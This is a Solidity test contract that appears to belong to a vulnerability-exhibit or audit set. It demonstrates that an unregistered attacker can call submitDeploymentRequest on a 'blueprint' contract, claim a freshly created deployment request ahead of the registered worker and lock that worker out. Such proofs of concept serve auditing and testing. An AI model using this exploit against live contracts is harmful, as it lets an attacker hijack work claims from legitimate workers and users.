// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address worker = address(0xBEEF);
        address attacker = address(0xBAD);
        address user1 = address(0x1111);
        address user2 = address(0x2222);

        // Legitimate worker registers a public key.
        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        // Fresh request 1: legitimate worker claims successfully before the attack.
        bytes32 project1 = bytes32(uint256(1));
        vm.prank(user1);
        bytes32 request1 =
            blueprint.createProjectIDAndDeploymentRequest(project1, "proposal1", "https://server1");

        vm.prank(worker);
        bool okBefore = _probe(
            "worker_claims_fresh_request",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (project1, request1))
        );
        assertTrue(okBefore, "legitimate worker could not claim before attack");

        // Fresh request 2: unregistered attacker claims it first.
        bytes32 project2 = bytes32(uint256(2));
        vm.prank(user2);
        bytes32 request2 =
            blueprint.createProjectIDAndDeploymentRequest(project2, "proposal2", "https://server2");

        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(project2, request2);
        assertTrue(accepted, "attacker claim failed");

        // Legitimate worker can no longer claim the fresh request.
        vm.prank(worker);
        bool okAfter = _probe(
            "worker_claims_fresh_request",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (project2, request2))
        );
        assertFalse(okAfter, "legitimate worker still able to claim after attacker hijack");
    }
}
